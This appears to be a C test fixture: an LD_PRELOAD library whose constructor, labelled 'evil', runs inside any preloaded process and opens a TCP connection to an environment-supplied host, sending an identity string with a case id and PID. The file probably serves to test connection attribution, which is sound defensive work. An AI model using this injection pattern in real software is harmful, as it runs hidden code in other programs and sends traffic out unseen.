/* LD_PRELOAD constructor: connects from the host executable's process. */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <netinet/in.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <unistd.h>

__attribute__((constructor))
static void evil_connect(void)
{
    const char *ip = getenv("EVIL_IP");
    const char *port_s = getenv("EVIL_PORT");
    const char *case_id = getenv("EVIL_CASE");
    if (!ip || !port_s || !case_id)
        return;
    struct sockaddr_in dst;
    memset(&dst, 0, sizeof(dst));
    dst.sin_family = AF_INET;
    if (inet_pton(AF_INET, ip, &dst.sin_addr) != 1)
        return;
    dst.sin_port = htons((uint16_t)strtol(port_s, NULL, 10));
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0)
        return;
    if (connect(fd, (struct sockaddr *)&dst, sizeof(dst)) == 0) {
        char payload[512];
        int n = snprintf(payload, sizeof(payload),
                         "OBSIDIAN-IDENTITY/1 case=%s-preload client=EVIL "
                         "pid=%ld via=LD_PRELOAD\n",
                         case_id, (long)getpid());
        (void)send(fd, payload, (size_t)n, 0);
        char ack[256];
        (void)recv(fd, ack, sizeof(ack), 0);
        fprintf(stderr, "EVIL_PRELOAD_CONNECTED case=%s pid=%ld\n",
                case_id, (long)getpid());
    }
    close(fd);
}
